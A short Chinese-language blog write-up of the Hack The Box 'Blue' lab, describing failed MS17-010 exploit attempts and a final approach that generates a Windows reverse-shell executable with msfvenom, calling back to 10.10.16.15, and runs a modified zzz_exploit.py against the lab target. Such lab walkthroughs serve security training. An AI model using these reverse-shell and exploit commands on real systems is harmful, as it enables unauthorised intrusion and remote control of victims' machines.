---
title: "HTB · Blue"
published: 2024-10-11T14:41:00.000+00:00
description: "本来是不太愿意用ms17-010直接打，但是看了一下smb的东西，好像也不太行： 但是尽量不适用msf吧： 这个失败了： 换一个： 简书的讲解： 这种方式也失败了。 最后使用了，这个办法： 生成一个木马： msfvenom -p windo"
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

本来是不太愿意用ms17-010直接打，但是看了一下smb的东西，好像也不太行：

但是尽量不适用msf吧：

这个失败了：

[https://github.com/mez-0/MS17-010-Python](https://github.com/mez-0/MS17-010-Python)

换一个：

简书的讲解：

[https://www.jianshu.com/p/430b2bbfdecc](https://www.jianshu.com/p/430b2bbfdecc)

这种方式也失败了。

最后使用了，这个办法：

![](./img-04.webp)

生成一个木马：

msfvenom -p windows/shell_reverse_tcp LHOST=10.10.16.15 LPORT=8889 -f exe EXITFUNC=thread -o shell.exe

![](./img-05.webp)

编辑zzz_exploit.py：

添加两个\\

![](./img-06.webp)

这个位置，添加相关操作：

![](./img-07.webp)

使用vim可能会报错，可以使用记事本打开，可能是vim的问题：

![](./img-08.webp)

运行：

python2 zzz_exploit.py 10.10.10.40 ntsvcs

![](./img-09.webp)

![](./img-10.webp)

![](./img-11.webp)